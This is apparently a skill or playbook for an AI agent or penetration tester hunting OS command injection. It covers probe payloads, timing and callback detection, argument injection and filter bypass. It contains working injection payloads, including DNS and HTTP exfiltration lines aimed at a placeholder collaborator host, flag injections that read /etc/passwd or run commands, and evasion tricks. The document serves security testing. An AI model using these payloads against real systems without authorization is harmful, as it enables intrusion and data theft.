---
name: hunt-command-injection
description: OS command injection — shell metacharacters, blind/OOB detection, timing differentials, argument injection, filter bypass. Must demonstrate execution (output, callback, file, or measured timing), never a mere error.
---

# OS COMMAND INJECTION HUNTING

**Core:** User input reaches a shell, an exec call, or a command's
argument vector without a hard boundary. The class proves by
*execution*: output, a callback, a file, or a measured timing
differential. An error message is a candidate, not a finding.

## DETECT — where commands hide

```
Any feature that shells out: ping/traceroute/nslookup tools, file
conversion (ImageMagick, ffmpeg, pandoc), archive extraction, PDF
generation, git/svn operations, backup/export jobs, DNS lookups,
email piping, template rendering with system calls, "run diagnostics"
admin panels, webhook testers, CI triggers, filename handling in
upload pipelines (the filename is the argument nobody sanitises).
```

First probes per parameter (harmless, distinctive):

```bash
; id                    # separator append
| id                    # pipe
`id`  $(id)             # substitution
&& id  || id            # conditional
%0a id                  # newline
sleep test: ; sleep 5   # blind timing probe (see PROVE)
```

## INTERPRET — read the failure mode

```
Output in response        → in-band: extract `id`, then prove data
                            access (read a file the app can read)
No output, delay observed → blind/time-based: go to the timing proof
No output, no delay       → try OOB (DNS/HTTP callback) and argument
                            injection before concluding anything
Error mentioning a binary → the input reached an exec call; the shell
                            may be absent (execve with argv) — switch
                            to argument injection
500 on metachars only     → a filter or a parser is choking; map which
                            characters survive before escalating
```

## ESCALATE

**Blind / OOB.** Exfiltrate through a channel you control:
```bash
; nslookup $(whoami).YOURCOLLABORATOR        # DNS exfil
; curl http://YOURCOLLABORATOR/$(id|base64)  # HTTP exfil
```
No callback listener available → the timing proof below is the
fallback, not a shrug.

**Timing differentials.** Baseline first (median of 5 clean requests),
then `sleep 5` variants in each syntax the target's shell accepts.
Record both numbers; the proof is the delta, not the feeling.

**Argument injection.** When input becomes an argument to a known
binary, inject flags, not separators:
```
tar:    --checkpoint=1 --checkpoint-action=exec=id
curl:   -o /path/file  /  --config <url>
wget:   --post-file=/etc/passwd  -O-
git:    --upload-pack=touch${IFS}/tmp/pwn
ffmpeg: -i http://attacker/x  (SSRF-adjacent; file read via concat)
find:   -exec id \;
zip:    --unzip-command
```
Filenames beginning with `-` are arguments too: upload or create a
file named `--checkpoint-action=exec=id`-style and let the pipeline
process it.

**Filter bypass.** Map the filter before fighting it:
```
${IFS} instead of space      a${IFS}b, cat$IFS/etc/passwd
quote splicing               'i'd, "i"d, i\d
path tricks                  /etc/passwd → /etc/./passwd, //etc/passwd
env indirection              $HOME, ${PATH:0:1}
encoding                     %0a, %3b, double URL-encoding at the
                             layer that decodes twice
wildcard expansion           cat /etc/p*sswd, /bin/c?t
```

## PROVE

The class requires an **execution artifact** (findings-lifecycle §9):
command output in the response, a callback received, a file the
command created (read it back), or a **measured delay** — baseline
median and treatment median recorded, threshold stated in advance
(e.g. treatment ≥ baseline + 4s on a `sleep 5`).
- Negative control: run the same probe shape against a sibling
  parameter/endpoint that does not shell out; a "delay" there too
  means the timing proof is measuring the network, not the shell.
- A finding on a different parameter than the one under test is
  filed under its own evidence; the tested parameter's coverage row
  stays open until it is itself proven or closed.

## BUDGET

Per parameter: the separator set (≤ 6 probes) → one escalation
family at a time (timing ≤ 5 baseline + 5 treatment per syntax;
OOB ≤ 3 payloads; argument injection ≤ 8 flag probes). Stop a
parameter when execution is proven, or when every family has run
once with no differential — record which families ran. Never loop
payload wordlists against a parameter that showed no signal.
